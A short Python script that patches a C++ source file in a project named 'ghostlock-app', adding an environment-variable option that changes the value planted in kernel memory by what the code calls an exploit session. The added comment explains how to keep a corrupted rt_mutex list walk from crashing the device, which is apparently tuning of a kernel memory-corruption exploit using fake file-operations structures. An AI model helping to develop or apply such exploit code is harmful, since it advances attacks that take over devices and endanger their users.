p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()

old = """            const uint64_t clean_value =
                    std::getenv("GLK_CLEAN_POISON") != nullptr
                        ? 0xdead000000001000ULL
                        : static_cast<uint64_t>(
                                  session::g_exploit_session.heap.current.fake_fops);"""
new = """            /* R is both the value planted at T and the node the follow-up
             * rt_mutex_enqueue() walks, so its +0x08/+0x10 must be zero or the
             * walk descends into whatever the payload page holds (measured: the
             * device faults even with a benign value).  GLK_CLEAN_ZEROVAL pins R
             * to an all-zero .bss window, which makes the walk terminate. */
            const uint64_t clean_value =
                    std::getenv("GLK_CLEAN_POISON") != nullptr
                        ? 0xdead000000001000ULL
                    : std::getenv("GLK_CLEAN_ZEROVAL") != nullptr
                        ? clean_alias(0x03d2e908ULL)
                        : static_cast<uint64_t>(
                                  session::g_exploit_session.heap.current.fake_fops);"""
assert old in s
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='').write(s)
print("GLK_CLEAN_ZEROVAL added")
